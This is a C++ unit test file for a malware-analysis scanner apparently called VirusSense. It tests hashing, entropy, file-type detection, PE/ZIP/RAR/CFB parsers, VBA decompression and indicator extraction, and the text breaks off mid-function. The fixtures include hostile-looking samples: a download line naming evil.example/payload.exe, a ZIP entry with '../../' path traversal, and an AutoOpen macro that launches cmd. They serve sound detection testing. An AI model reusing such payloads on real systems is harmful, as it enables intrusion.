// VirusSense unit tests - dependency-free, run via CTest.
#include <algorithm>
#include <cstdio>
#include <cstring>
#include <limits>
#include <string>
#include <vector>

#include "core/buffer.hpp"
#include "core/entropy.hpp"
#include "core/file_type.hpp"
#include "core/hashing.hpp"
#include "core/json.hpp"
#include "core/scoring.hpp"
#include "core/safe_math.hpp"
#include "core/strings.hpp"
#include "core/types.hpp"
#include "intel/api_db.hpp"
#include "intel/ioc_patterns.hpp"
#include "intel/rule_db.hpp"
#include "parsers/archive_parser.hpp"
#include "parsers/cfb.hpp"
#include "parsers/ovba.hpp"
#include "parsers/pe_parser.hpp"
#include "parsers/script_parser.hpp"
#include "report/console_report.hpp"
#include "report/markdown_report.hpp"

static int g_total = 0;
static int g_fail = 0;

#define CHECK(cond)                                                          \
    do {                                                                     \
        ++g_total;                                                           \
        if (!(cond)) {                                                       \
            ++g_fail;                                                        \
            std::printf("FAIL %s:%d: %s\n", __FILE__, __LINE__, #cond);      \
        }                                                                    \
    } while (0)

#define CHECK_EQ(a, b)                                                       \
    do {                                                                     \
        ++g_total;                                                           \
        if (!((a) == (b))) {                                                 \
            ++g_fail;                                                        \
            std::printf("FAIL %s:%d: %s == %s\n", __FILE__, __LINE__, #a, #b); \
        }                                                                    \
    } while (0)

using namespace vs;

static void put16(std::vector<uint8_t>& v, size_t off, uint16_t x) {
    v[off] = static_cast<uint8_t>(x);
    v[off + 1] = static_cast<uint8_t>(x >> 8);
}
static void put32(std::vector<uint8_t>& v, size_t off, uint32_t x) {
    for (int i = 0; i < 4; ++i) v[off + i] = static_cast<uint8_t>(x >> (8 * i));
}
static void put64(std::vector<uint8_t>& v, size_t off, uint64_t x) {
    for (int i = 0; i < 8; ++i) v[off + i] = static_cast<uint8_t>(x >> (8 * i));
}
static void putBytes(std::vector<uint8_t>& v, size_t off, const char* s) {
    std::memcpy(v.data() + off, s, std::strlen(s));
}

static void testHashes() {
    CHECK_EQ(md5Hex(std::string("")), std::string("d41d8cd98f00b204e9800998ecf8427e"));
    CHECK_EQ(md5Hex(std::string("abc")), std::string("900150983cd24fb0d6963f7d28e17f72"));
    CHECK_EQ(md5Hex(std::string("The quick brown fox jumps over the lazy dog")),
             std::string("9e107d9d372bb6826bd81d3542a419d6"));
    CHECK_EQ(sha256Hex(std::string("")),
             std::string("e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"));
    CHECK_EQ(sha256Hex(std::string("abc")),
             std::string("ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad"));
    // streaming must equal one-shot
    const std::string msg(10000, 'x');
    Md5 m;
    Sha256 s;
    for (size_t i = 0; i < msg.size(); i += 999) {
        const size_t n = std::min<size_t>(999, msg.size() - i);
        m.update(reinterpret_cast<const uint8_t*>(msg.data()) + i, n);
        s.update(reinterpret_cast<const uint8_t*>(msg.data()) + i, n);
    }
    CHECK_EQ(m.finalHex(), md5Hex(msg));
    CHECK_EQ(s.finalHex(), sha256Hex(msg));
}

static void testEntropy() {
    const std::vector<uint8_t> zeros(4096, 0);
    CHECK(shannonEntropy(zeros.data(), zeros.size()) < 0.001);
    std::vector<uint8_t> uniform(256);
    for (int i = 0; i < 256; ++i) uniform[i] = static_cast<uint8_t>(i);
    CHECK(shannonEntropy(uniform.data(), uniform.size()) > 7.99);
    CHECK_EQ(shannonEntropy(nullptr, 0), 0.0);
}

static void testBuffer() {
    const uint8_t data[] = {0x01, 0x02, 0x03};
    ByteReader rd(data, 3);
    uint32_t v = 0;
    CHECK(!rd.u32(v));
    uint16_t w = 0;
    CHECK(rd.u16(w));
    CHECK_EQ(w, 0x0201);
    CHECK(!rd.u16(w));
    CHECK(rd.at(0, 3) != nullptr);
    CHECK(rd.at(1, 3) == nullptr);

    const uint8_t vint[] = {0x80, 0x01};
    ByteReader vr(vint, 2);
    uint64_t x = 0;
    CHECK(vr.vint(x));
    CHECK_EQ(x, 128u);
    const uint8_t bad[10] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
    ByteReader br(bad, 10);
    CHECK(!br.vint(x));

    std::string out;
    CHECK(base64Decode("SGVsbG8=", out, 1024));
    CHECK_EQ(out, std::string("Hello"));
    CHECK(!base64Decode("!!!invalid!!!", out, 1024));
    std::string wide("H\0e\0l\0l\0o\0", 10), ascii;
    CHECK(utf16ToAsciiIfPrintable(wide, ascii));
    CHECK_EQ(ascii, std::string("Hello"));
}

static void testFileType() {
    FileFacts f;
    f.extension = "exe";
    const uint8_t mz[] = {'M', 'Z', 0, 0};
    classifyFile(mz, 4, f);
    CHECK_EQ(f.type, std::string("pe"));
    f.extension = "pdf";
    classifyFile(mz, 4, f);
    CHECK(f.extensionMismatch);

    FileFacts z;
    z.extension = "zip";
    const uint8_t pk[] = {'P', 'K', 3, 4};
    classifyFile(pk, 4, z);
    CHECK_EQ(z.type, std::string("zip"));

    FileFacts p;
    p.extension = "pdf";
    const char* pdf = "%PDF-1.7";
    classifyFile(reinterpret_cast<const uint8_t*>(pdf), 8, p);
    CHECK_EQ(p.type, std::string("pdf"));

    FileFacts b;
    b.extension = "bat";
    const char* bat = "@echo off\r\necho hi\r\n";
    classifyFile(reinterpret_cast<const uint8_t*>(bat), std::strlen(bat), b);
    CHECK_EQ(b.type, std::string("script"));
    CHECK_EQ(b.scriptLang, std::string("batch"));
}

static void testStrings() {
    const char buf[] = "hello world\x00\x01\x02h\0e\0l\0l\0o\0 \0w\0o\0r\0l\0d\0";
    auto strs = extractStrings(reinterpret_cast<const uint8_t*>(buf), sizeof(buf) - 1, 5, 100);
    bool ascii = false, wide = false;
    for (const auto& s : strs) {
        if (s.value == "hello world" && !s.wide) ascii = true;
        if (s.value == "hello world" && s.wide) wide = true;
    }
    CHECK(ascii);
    CHECK(wide);
}

static void testJson() {
    CHECK_EQ(jsonEscape("a\"b\\c\n"), std::string("a\\\"b\\\\c\\n"));
    CHECK(jsonEscape("\x01").find("\\u0001") != std::string::npos);
    const std::string bad = "a\xFF" "b";
    CHECK(jsonEscape(bad).find("\xEF\xBF\xBD") != std::string::npos);
    CHECK(jsonEscape(std::string("\xC0\x80", 2)).find("\xEF\xBF\xBD") != std::string::npos);
    CHECK(jsonEscape(std::string("\xED\xA0\x80", 3)).find("\xEF\xBF\xBD") != std::string::npos);
    CHECK(jsonEscape(std::string("\xF4\x90\x80\x80", 4)).find("\xEF\xBF\xBD") != std::string::npos);
    CHECK_EQ(jsonEscape(std::string("\xE2\x82\xAC", 3)), std::string("\xE2\x82\xAC", 3));
    JsonWriter j;
    j.beginObject();
    j.field("a", 1);
    j.key("arr");
    j.beginArray();
    j.valueString("x");
    j.valueBool(true);
    j.endArray();
    j.endObject();
    CHECK_EQ(j.str(), std::string("{\"a\":1,\"arr\":[\"x\",true]}"));
}

static void testApiDb() {
    const ApiInfo* a = lookupApi("CreateRemoteThread");
    CHECK(a != nullptr);
    CHECK_EQ(a->weight, 10);
    a = lookupApi("URLDownloadToFileW");
    CHECK(a != nullptr);
    CHECK_EQ(a->weight, 8);
    a = lookupApi("SetWindowsHookExA");
    CHECK(a != nullptr);
    CHECK_EQ(a->weight, 8);
    CHECK(lookupApi("MessageBoxA") == nullptr);
    CHECK(lookupApi("") == nullptr);
}

static void testScoringAndRules() {
    AnalysisResult r;
    addEvidence(r, "pe", "api", "spam", "", 500, Severity::High, {"api:alloc"});
    computeScore(r);
    CHECK_EQ(r.score, 45); // api cap
    CHECK_EQ(r.verdict, std::string("medium"));

    AnalysisResult r2;
    addEvidence(r2, "pe", "api", "CreateRemoteThread", "", 10, Severity::High,
                {"api:remote_thread"});
    addEvidence(r2, "pe", "api", "WriteProcessMemory", "", 8, Severity::High, {"api:write_mem"});
    addEvidence(r2, "pe", "api", "WinHttpSendRequest", "", 5, Severity::Medium, {"net:http"});
    evaluateRules(r2);
    bool rat = false;
    for (const auto& hit : r2.rules)
        if (hit.id == "rat_injection") rat = true;
    CHECK(rat);
    computeScore(r2);
    CHECK(r2.score > 50);

    CHECK_EQ(std::string(verdictFromScore(20)), std::string("low"));
    CHECK_EQ(std::string(verdictFromScore(21)), std::string("medium"));
    CHECK_EQ(std::string(verdictFromScore(50)), std::string("medium"));
    CHECK_EQ(std::string(verdictFromScore(51)), std::string("high"));
    CHECK_EQ(std::string(verdictFromScore(80)), std::string("high"));
    CHECK_EQ(std::string(verdictFromScore(81)), std::string("critical"));
}

static void testIocs() {
    AnalysisResult r;
    scanTextForIocs("fetch http://evil.example/payload.exe from 1.2.3.4 not 999.1.1.1", "test", r);
    bool url = false, ip = false, badIp = false;
    for (const auto& i : r.iocs) {
        if (i.kind == "url" && i.value.find("evil.example") != std::string::npos) url = true;
        if (i.kind == "ip" && i.value == "1.2.3.4") ip = true;
        if (i.kind == "ip" && i.value == "999.1.1.1") badIp = true;
    }
    CHECK(url);
    CHECK(ip);
    CHECK(!badIp);
}

// Minimal hand-built PE with one import: KERNEL32.dll!CreateRemoteThread.
static std::vector<uint8_t> buildTinyPe() {
    std::vector<uint8_t> b(0x800, 0);
    putBytes(b, 0, "MZ");
    put32(b, 0x3C, 0x80);
    putBytes(b, 0x80, "PE");
    put16(b, 0x84, 0x14c);       // machine
    put16(b, 0x86, 2);           // sections
    put32(b, 0x88, 0x65000000);  // timestamp
    put16(b, 0x94, 0xE0);        // sizeOpt
    put16(b, 0x96, 0x102);       // chars
    const size_t opt = 0x98;
    put16(b, opt, 0x10b);
    put32(b, opt + 16, 0x1000);   // EP
    put32(b, opt + 28, 0x400000); // image base
    put32(b, opt + 56, 0x4000);   // size of image
    put32(b, opt + 60, 0x200);    // size of headers
    put16(b, opt + 68, 3);        // console
    put16(b, opt + 70, 0x140);    // ASLR|DEP
    put32(b, opt + 92, 16);       // num dirs
    put32(b, opt + 96 + 8, 0x2000); // import dir rva
    put32(b, opt + 96 + 12, 40);
    // sections at opt+0xE0 = 0x178
    putBytes(b, 0x178, ".text");
    put32(b, 0x178 + 8, 0x1000);
    put32(b, 0x178 + 12, 0x1000);
    put32(b, 0x178 + 16, 0x200);
    put32(b, 0x178 + 20, 0x200);
    put32(b, 0x178 + 36, 0x60000020);
    putBytes(b, 0x1A0, ".rdata");
    put32(b, 0x1A0 + 8, 0x1000);
    put32(b, 0x1A0 + 12, 0x2000);
    put32(b, 0x1A0 + 16, 0x400);
    put32(b, 0x1A0 + 20, 0x400);
    put32(b, 0x1A0 + 36, 0x40000040);
    // import descriptor at file 0x400 (rva 0x2000)
    put32(b, 0x400, 0x2100); // OFT
    put32(b, 0x40C, 0x2080); // name
    put32(b, 0x410, 0x2180); // FT
    putBytes(b, 0x480, "KERNEL32.dll");
    put32(b, 0x500, 0x2200); // INT[0]
    put32(b, 0x580, 0x2200); // IAT[0]
    putBytes(b, 0x602, "CreateRemoteThread");
    return b;
}

static void testPeParser() {
    auto b = buildTinyPe();
    AnalysisResult r;
    analyzePe(b.data(), b.size(), Options{}, r);
    CHECK(r.pe.has_value());
    CHECK(r.pe->valid);
    CHECK_EQ(r.pe->sections.size(), 2u);
    CHECK_EQ(r.pe->imports.size(), 1u);
    CHECK_EQ(r.pe->imports[0].funcs.size(), 1u);
    CHECK_EQ(r.pe->imports[0].funcs[0], std::string("CreateRemoteThread"));
    CHECK_EQ(r.pe->imphash, md5Hex(std::string("kernel32.createremotethread")));
    bool apiHit = false;
    for (const auto& e : r.evidence)
        if (e.kind == "api" && e.title == "CreateRemoteThread") apiHit = true;
    CHECK(apiHit);

    // truncated file must not crash and must report invalid
    AnalysisResult r2;
    analyzePe(b.data(), 0x90, Options{}, r2);
    CHECK(r2.pe.has_value());
    CHECK(!r2.pe->valid);

    // garbage must not crash
    std::vector<uint8_t> garbage(512);
    for (size_t i = 0; i < garbage.size(); ++i) garbage[i] = static_cast<uint8_t>(i * 7);
    garbage[0] = 'M';
    garbage[1] = 'Z';
    AnalysisResult r3;
    analyzePe(garbage.data(), garbage.size(), Options{}, r3);
    CHECK(r3.pe.has_value());
}

static void testZipParser() {
    // stored entry "evil.exe" + traversal entry "../../x.bat"
    std::vector<uint8_t> z;
    auto app16 = [&](uint16_t v) { z.push_back(v & 0xFF); z.push_back(v >> 8); };
    auto app32 = [&](uint32_t v) { for (int i = 0; i < 4; ++i) z.push_back((v >> (8 * i)) & 0xFF); };
    auto appStr = [&](const std::string& s) { z.insert(z.end(), s.begin(), s.end()); };
    struct Ent { std::string name; std::string data; size_t localOff; };
    std::vector<Ent> ents = {{"evil.exe", "MZstub", 0}, {"../../x.bat", "@echo off", 0}};
    for (auto& e : ents) {
        e.localOff = z.size();
        app32(0x04034b50); app16(20); app16(0); app16(0); app16(0); app16(0);
        app32(0); app32(static_cast<uint32_t>(e.data.size()));
        app32(static_cast<uint32_t>(e.data.size()));
        app16(static_cast<uint16_t>(e.name.size())); app16(0);
        appStr(e.name); appStr(e.data);
    }
    const size_t cdStart = z.size();
    for (const auto& e : ents) {
        app32(0x02014b50); app16(20); app16(20); app16(0); app16(0); app16(0); app16(0);
        app32(0); app32(static_cast<uint32_t>(e.data.size()));
        app32(static_cast<uint32_t>(e.data.size()));
        app16(static_cast<uint16_t>(e.name.size())); app16(0); app16(0); app16(0); app16(0);
        app32(0); app32(static_cast<uint32_t>(e.localOff));
        appStr(e.name);
    }
    const size_t cdSize = z.size() - cdStart;
    app32(0x06054b50); app16(0); app16(0); app16(2); app16(2);
    app32(static_cast<uint32_t>(cdSize)); app32(static_cast<uint32_t>(cdStart)); app16(0);

    FileFacts f;
    f.type = "zip";
    AnalysisResult r;
    analyzeArchive(z.data(), z.size(), f, Options{}, r);
    CHECK(r.archive.has_value());
    CHECK_EQ(r.archive->entries.size(), 2u);
    CHECK_EQ(r.archive->execCount, 1u);
    bool traversal = false;
    for (const auto& e : r.evidence)
        for (const auto& t : e.tags)
            if (t == "arch:traversal") traversal = true;
    CHECK(traversal);

    std::vector<uint8_t> out;
    CHECK(readZipEntry(z.data(), z.size(), r.archive->entries[0], out, 1024));
    CHECK_EQ(std::string(out.begin(), out.end()), std::string("MZstub"));
    CHECK(!readZipEntry(z.data(), z.size(), r.archive->entries[0], out, 2));
    CHECK(out.empty());

    // The same ZIP with a PE-like prefix: offsets are relative to the ZIP,
    // not to the beginning of the combined file.
    std::vector<uint8_t> sfx(0x200, 0);
    sfx[0] = 'M';
    sfx[1] = 'Z';
    sfx.insert(sfx.end(), z.begin(), z.end());
    FileFacts sfxFacts;
    sfxFacts.type = "pe+zip";
    AnalysisResult sfxResult;
    analyzeArchive(sfx.data(), sfx.size(), sfxFacts, Options{}, sfxResult);
    CHECK(sfxResult.archive.has_value());
    if (sfxResult.archive) {
        CHECK_EQ(sfxResult.archive->entries.size(), 2u);
        if (!sfxResult.archive->entries.empty()) {
            CHECK(readZipEntry(sfx.data(), sfx.size(), sfxResult.archive->entries[0], out, 1024));
            CHECK_EQ(std::string(out.begin(), out.end()), std::string("MZstub"));
        }
    }

    // A fake empty EOCD at the end of the archive comment must not hide the
    // real central directory, either for ZIP or for a prefixed SFX archive.
    for (bool prefixed : {false, true}) {
        std::vector<uint8_t> sample = prefixed ? sfx : z;
        const size_t realEocd = sample.size() - 22;
        std::vector<uint8_t> fakeEocd(22, 0);
        put32(fakeEocd, 0, 0x06054b50);
        sample.insert(sample.end(), fakeEocd.begin(), fakeEocd.end());
        put16(sample, realEocd + 20, 22);
        FileFacts commentFacts;
        commentFacts.type = prefixed ? "pe+zip" : "zip";
        AnalysisResult commentResult;
        analyzeArchive(sample.data(), sample.size(), commentFacts, Options{}, commentResult);
        CHECK(commentResult.archive.has_value());
        if (commentResult.archive) {
            CHECK_EQ(commentResult.archive->entries.size(), 2u);
        } else {
            CHECK(false);
        }
    }

    // A fake EOCD with a base tie and a real central-header signature must
    // not win merely because it occurs later in the comment.
    for (bool prefixed : {false, true}) {
        std::vector<uint8_t> sample = prefixed ? sfx : z;
        const size_t realEocd = sample.size() - 22;
        const size_t fakePos = sample.size();
        const size_t zipBase = prefixed ? 0x200 : 0;
        const size_t absoluteCdStart = zipBase + cdStart;
        std::vector<uint8_t> fakeEocd(22, 0);
        put32(fakeEocd, 0, 0x06054b50);
        put16(fakeEocd, 8, 1);
        put16(fakeEocd, 10, 1);
        put32(fakeEocd, 12, static_cast<uint32_t>(fakePos - absoluteCdStart));
        put32(fakeEocd, 16, static_cast<uint32_t>(cdStart));
        sample.insert(sample.end(), fakeEocd.begin(), fakeEocd.end());
        put16(sample, realEocd + 20, 22);
        FileFacts tieFacts;
        tieFacts.type = prefixed ? "pe+zip" : "zip";
        AnalysisResult tieResult;
        analyzeArchive(sample.data(), sample.size(), tieFacts, Options{}, tieResult);
        CHECK(tieResult.archive.has_value());
        if (tieResult.archive) {
            CHECK_EQ(tieResult.archive->entries.size(), 2u);
            CHECK(tieResult.archive->listingComplete);
        } else {
            CHECK(false);
        }
    }

    // An empty EOCD at file offset zero must not hide a later non-empty SFX.
    std::vector<uint8_t> leadingEmpty(22, 0);
    put32(leadingEmpty, 0, 0x06054b50);
    std::vector<uint8_t> combined = leadingEmpty;
    combined.insert(combined.end(), sfx.begin(), sfx.end());
    FileFacts combinedFacts;
    combinedFacts.type = "zip";
    AnalysisResult combinedResult;
    analyzeArchive(combined.data(), combined.size(), combinedFacts, Options{}, combinedResult);
    CHECK(combinedResult.archive.has_value());
    if (combinedResult.archive) {
        CHECK_EQ(combinedResult.archive->entries.size(), 2u);
    } else {
        CHECK(false);
    }

    // Empty ZIP64 uses sentinel EOCD fields and a separate ZIP64 EOCD record.
    std::vector<uint8_t> emptyZip64(98, 0);
    put32(emptyZip64, 0, 0x06064b50);
    put64(emptyZip64, 4, 44);
    put64(emptyZip64, 32, 0);
    put64(emptyZip64, 40, 0);
    put64(emptyZip64, 48, 0);
    put32(emptyZip64, 56, 0x07064b50);
    put64(emptyZip64, 64, 0);
    put32(emptyZip64, 72, 1);
    put32(emptyZip64, 76, 0x06054b50);
    put16(emptyZip64, 84, 0xFFFF);
    put16(emptyZip64, 86, 0xFFFF);
    put32(emptyZip64, 88, 0xFFFFFFFFu);
    put32(emptyZip64, 92, 0xFFFFFFFFu);
    FileFacts empty64Facts;
    empty64Facts.type = "zip";
    AnalysisResult empty64Result;
    analyzeArchive(emptyZip64.data(), emptyZip64.size(), empty64Facts, Options{}, empty64Result);
    CHECK(empty64Result.archive.has_value());
    if (empty64Result.archive) {
        CHECK(empty64Result.archive->entries.empty());
        CHECK(empty64Result.archive->listingComplete);
    } else {
        CHECK(false);
    }

    // ZIP64 extra field for the first central-directory entry.
    const size_t firstNameLen = static_cast<size_t>(z[cdStart + 28]) |
                                (static_cast<size_t>(z[cdStart + 29]) << 8);
    const size_t extraPos = cdStart + 46 + firstNameLen;
    const size_t oldEocd = z.size() - 22;
    z.insert(z.begin() + extraPos, 12, 0);
    put16(z, cdStart + 30, 12);
    put32(z, cdStart + 24, 0xFFFFFFFFu);
    put16(z, extraPos, 1);
    put16(z, extraPos + 2, 8);
    put64(z, extraPos + 4, 6);
    const size_t newEocd = oldEocd + 12;
    put32(z, newEocd + 12, static_cast<uint32_t>(cdSize + 12));
    FileFacts zip64Facts;
    zip64Facts.type = "zip";
    AnalysisResult zip64Result;
    analyzeArchive(z.data(), z.size(), zip64Facts, Options{}, zip64Result);
    CHECK(zip64Result.archive.has_value());
    if (zip64Result.archive && zip64Result.archive->entries.size() == 2) {
        CHECK_EQ(zip64Result.archive->entries[0].size, 6u);
        CHECK(readZipEntry(z.data(), z.size(), zip64Result.archive->entries[0], out, 1024));
        CHECK_EQ(std::string(out.begin(), out.end()), std::string("MZstub"));
    } else {
        CHECK(false);
    }
}

static void testRar5Parser() {
    std::vector<uint8_t> z;
    auto vint = [&](uint64_t v) {
        do {
            uint8_t b = v & 0x7F;
            v >>= 7;
            if (v) b |= 0x80;
            z.push_back(b);
        } while (v);
    };
    auto appStr = [&](const std::string& s) { z.insert(z.end(), s.begin(), s.end()); };
    appStr(std::string("Rar!\x1A\x07\x01\x00", 8));
    // main header: type 4, no extra/data
    {
        std::vector<uint8_t> h;
        auto hv = [&](uint64_t v) {
            do { uint8_t b = v & 0x7F; v >>= 7; if (v) b |= 0x80; h.push_back(b); } while (v);
        };
        hv(4); hv(0); hv(0); // type, flags, archive flags
        for (int i = 0; i < 4; ++i) z.push_back(0); // crc placeholder
        vint(h.size());
        z.insert(z.end(), h.begin(), h.end());
    }
    // file header: type 2, extra area with encryption record
    {
        std::vector<uint8_t> h;
        auto hv = [&](uint64_t v) {
            do { uint8_t b = v & 0x7F; v >>= 7; if (v) b |= 0x80; h.push_back(b); } while (v);
        };
        const std::string name = "setup.exe";
        hv(2);          // type: file
        hv(0x0001);     // flags: extra area present
        hv(5);          // extra size: ambiguous whole-record vs type-relative records
        hv(0);          // file flags
        hv(1000);       // unpacked size
        hv(0);          // attributes
        hv(0);          // compression info
        hv(0);          // host os
        hv(name.size());
        for (char c : name) h.push_back(static_cast<uint8_t>(c));
        // Whole-record interpretation consumes 03 01 AA, then 02 02.
        // Type-relative interpretation would incorrectly skip into record two.
        const uint8_t extra[] = {3, 1, 0xAA, 2, 2};
        h.insert(h.end(), extra, extra + sizeof(extra));
        for (int i = 0; i < 4; ++i) z.push_back(0);
        vint(h.size());
        z.insert(z.end(), h.begin(), h.end());
    }
    FileFacts f;
    f.type = "rar";
    AnalysisResult r;
    analyzeArchive(z.data(), z.size(), f, Options{}, r);
    CHECK(r.archive.has_value());
    if (!r.archive) return;
    CHECK_EQ(r.archive->format, std::string("rar5"));
    CHECK_EQ(r.archive->entries.size(), 1u);
    if (r.archive->entries.size() != 1) return;
    CHECK_EQ(r.archive->entries[0].name, std::string("setup.exe"));
    CHECK(r.archive->encrypted);
    CHECK_EQ(r.archive->execCount, 1u);
}

static std::vector<uint8_t> makeMiniCfb() {
    constexpr uint32_t end = 0xFFFFFFFEu;
    constexpr uint32_t freeSid = 0xFFFFFFFFu;
    std::vector<uint8_t> c(2560, 0); // header + FAT + directory + mini stream + mini FAT
    putBytes(c, 0, "\xD0\xCF\x11\xE0\xA1\xB1\x1A\xE1");
    put16(c, 0x1E, 9);
    put16(c, 0x20, 6);
    put32(c, 0x2C, 1);             // one FAT sector
    put32(c, 0x30, 1);             // directory sector
    put32(c, 0x38, 4096);          // mini cutoff
    put32(c, 0x3C, 3);             // mini FAT sector
    put32(c, 0x40, 1);
    put32(c, 0x44, end);
    put32(c, 0x48, 0);
    for (int i = 0; i < 109; ++i) put32(c, 0x4C + i * 4, freeSid);
    put32(c, 0x4C, 0);             // inline DIFAT -> FAT sector 0
    for (int i = 0; i < 128; ++i) {
        put32(c, 512 + i * 4, freeSid);
        put32(c, 2048 + i * 4, freeSid);
    }
    for (uint32_t sid = 0; sid < 4; ++sid) put32(c, 512 + sid * 4, end);

    const size_t dir = 1024;
    for (int i = 0; i < 4; ++i) {
        put32(c, dir + i * 128 + 0x44, freeSid);
        put32(c, dir + i * 128 + 0x48, freeSid);
        put32(c, dir + i * 128 + 0x4C, freeSid);
    }
    c[dir + 0x42] = 5;             // root entry
    put32(c, dir + 0x4C, 1);       // child stream
    put32(c, dir + 0x74, 2);       // mini stream in sector 2
    put32(c, dir + 0x78, 128);
    const size_t stream = dir + 128;
    c[stream + 0x42] = 2;          // stream entry
    put32(c, stream + 0x74, 0);    // first mini sector
    put32(c, stream + 0x78, 128);
    for (int i = 0; i < 128; ++i) c[1536 + i] = 'A';
    put32(c, 2048, 1);             // mini sector 0 -> 1
    put32(c, 2048 + 4, end);       // mini sector 1 -> end
    return c;
}

static void testCfbMiniFatChains() {
    const std::vector<uint8_t> valid = makeMiniCfb();
    CfbFile file;
    CHECK(file.parse(valid.data(), valid.size()));
    if (file.entries().size() != 1) {
        CHECK(false);
        return;
    }
    std::vector<uint8_t> out;
    CHECK(file.readStream(file.entries()[0], out, 128));
    CHECK_EQ(out.size(), 128u);

    std::vector<uint8_t> cyclic = valid;
    put32(cyclic, 2048, 0);        // mini sector 0 points to itself
    CfbFile cycleFile;
    CHECK(cycleFile.parse(cyclic.data(), cyclic.size()));
    if (cycleFile.entries().size() == 1) {
        CHECK(!cycleFile.readStream(cycleFile.entries()[0], out, 128));
        CHECK(out.empty());
    } else {
        CHECK(false);
    }

    std::vector<uint8_t> extra = valid;
    CfbFile extraFile;
    CHECK(extraFile.parse(extra.data(), extra.size()));
    if (extraFile.entries().size() == 1) {
        CfbEntry shortEntry = extraFile.entries()[0];
        shortEntry.size = 64;      // chain continues after the declared stream size
        CHECK(!extraFile.readStream(shortEntry, out, 64));
        CHECK(out.empty());
    } else {
        CHECK(false);
    }
}

static void testSecurityRegressions() {
    uint64_t u64 = 0;
    CHECK(!checkedAdd64(std::numeric_limits<uint64_t>::max(), 1, u64));
    CHECK(checkedAdd64(10, 20, u64) && u64 == 30);
    CHECK(!checkedSub64(3, 4, u64));
    size_t sizeValue = 0;
    CHECK(!checkedMulSize(std::numeric_limits<size_t>::max(), 2, sizeValue));
    CHECK(rangeInBuffer(2, 2, 4));
    CHECK(!rangeInBuffer(3, 2, 4));

    const uint8_t tiny[] = {'M', 'Z'};
    AnalysisResult tinyResult;
    analyzePe(tiny, sizeof(tiny), Options{}, tinyResult);
    CHECK(tinyResult.pe.has_value());
    CHECK(!tinyResult.pe->valid);

    // A debug pointer near UINT32_MAX must never be used as a raw pointer.
    auto pe = buildTinyPe();
    const size_t opt = 0x98;
    put32(pe, opt + 96 + 6 * 8, 0x2280);
    put32(pe, opt + 96 + 6 * 8 + 4, 28);
    put32(pe, 0x680 + 12, 2);
    put32(pe, 0x680 + 16, 28);
    put32(pe, 0x680 + 24, 0xFFFFFFF0u);
    AnalysisResult peResult;
    analyzePe(pe.data(), pe.size(), Options{}, peResult);
    CHECK(peResult.pe.has_value());
    CHECK(peResult.pe->pdbPath.empty());

    // body + hsize wraps in the old code; it must be rejected before parsing.
    std::vector<uint8_t> rar = {'R', 'a', 'r', '!', '\x1A', '\x07', '\x01', '\x00'};
    for (int i = 0; i < 4; ++i) rar.push_back(0);
    uint64_t hsize = std::numeric_limits<uint64_t>::max() - 21;
    do {
        uint8_t b = hsize & 0x7F;
        hsize >>= 7;
        if (hsize) b |= 0x80;
        rar.push_back(b);
    } while (hsize);
    for (int i = 0; i < 16; ++i) rar.push_back(0);
    FileFacts rarFacts;
    rarFacts.type = "rar";
    AnalysisResult rarResult;
    analyzeArchive(rar.data(), rar.size(), rarFacts, Options{}, rarResult);
    CHECK(rarResult.archive.has_value());
    CHECK(!rarResult.archive->listingComplete);

    // nextAbs + nextSize wrapped in the old 7z probe.
    std::vector<uint8_t> seven(32, 0);
    putBytes(seven, 0, "7z\xBC\xAF\x27\x1C");
    put64(seven, 12, std::numeric_limits<uint64_t>::max() - 100);
    put64(seven, 20, 100);
    FileFacts sevenFacts;
    sevenFacts.type = "7z";
    AnalysisResult sevenResult;
    analyzeArchive(seven.data(), seven.size(), sevenFacts, Options{}, sevenResult);
    CHECK(sevenResult.archive.has_value());
    CHECK(!sevenResult.archive->listingComplete);

    // Excessive FAT metadata must be rejected before reserve/allocation.
    std::vector<uint8_t> cfb(512, 0);
    putBytes(cfb, 0, "\xD0\xCF\x11\xE0\xA1\xB1\x1A\xE1");
    put16(cfb, 0x1E, 9);
    put16(cfb, 0x20, 6);
    put32(cfb, 0x2C, 0xFFFFFFFFu);
    put32(cfb, 0x38, 4096);
    put32(cfb, 0x3C, 0xFFFFFFFEu);
    put32(cfb, 0x44, 0xFFFFFFFEu);
    CfbFile cfbFile;
    CHECK(!cfbFile.parse(cfb.data(), cfb.size()));
    CHECK(!cfbFile.error().empty());

    // A tiny public IOC limit used to make the chunk loop non-advancing.
    AnalysisResult iocResult;
    iocResult.opts.iocTextLimit = 1;
    scanTextForIocs(std::string(5000, '!'), "test", iocResult);
    CHECK(iocResult.iocs.empty());
}

static void testOvba() {
    // container: signature + one compressed chunk "ABC" + copy(offset 3, len 6)
    std::vector<uint8_t> c = {0x01, 0x05, 0x80, 0x08, 'A', 'B', 'C', 0x03, 0x20};
    std::string out;
    CHECK(ovbaDecompress(c.data(), c.size(), 0, out, 4096));
    CHECK_EQ(out, std::string("ABCABCABC"));

    // all-literal chunk
    std::vector<uint8_t> lit = {0x01};
    const std::string payload = "Sub AutoOpen()\r\nShell \"cmd\"\r\nEnd Sub\r\n";
    size_t i = 0;
    while (i < payload.size()) {
        std::vector<uint8_t> chunk;
        chunk.push_back(0x00); // flag byte: 8 literals
        for (int k = 0; k < 8 && i < payload.size(); ++k) chunk.push_back(payload[i++]);
        const uint16_t header = static_cast<uint16_t>(0x8000 | (chunk.size() + 2 - 3));
        lit.push_back(header & 0xFF);
        lit.push_back(header >> 8);
        lit.insert(lit.end(), chunk.begin(), chunk.end());
    }
    std::string out2;
    CHECK(ovbaDecompress(lit.data(), lit.size(), 0, out2, 4096));
    CHECK_EQ(out2, payload);

    // hostile copy offset must not read out of bounds
    std::vector<uint8_t> bad = {0x01, 0x05, 0x80, 0x08, 'A', 'B', 'C', 0xFF, 0xFF};
    std::string out3;
    ovbaDecompress(bad.data(), bad.size(), 0, out3, 4096); // must not crash
    CHECK(out3.size() <= 4096);
}

static std::string b64encode(const std::string& in) {
    static const char* tbl = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    std::string out;
    size_t i = 0;
    while (i < in.size()) {
        const uint32_t a = static_cast<uint8_t>(in[i]);
        const uint32_t b = i + 1 < in.size() ? static_cast<uint8_t>(in[i + 1]) : 0;
        const uint32_t c = i + 2 < in.size() ? static_cast<uint8_t>(in[i + 2]) : 0;
        out.push_back(tbl[a >> 2]);
        out.push_back(tbl[((a & 3) << 4) | (b >> 4)]);
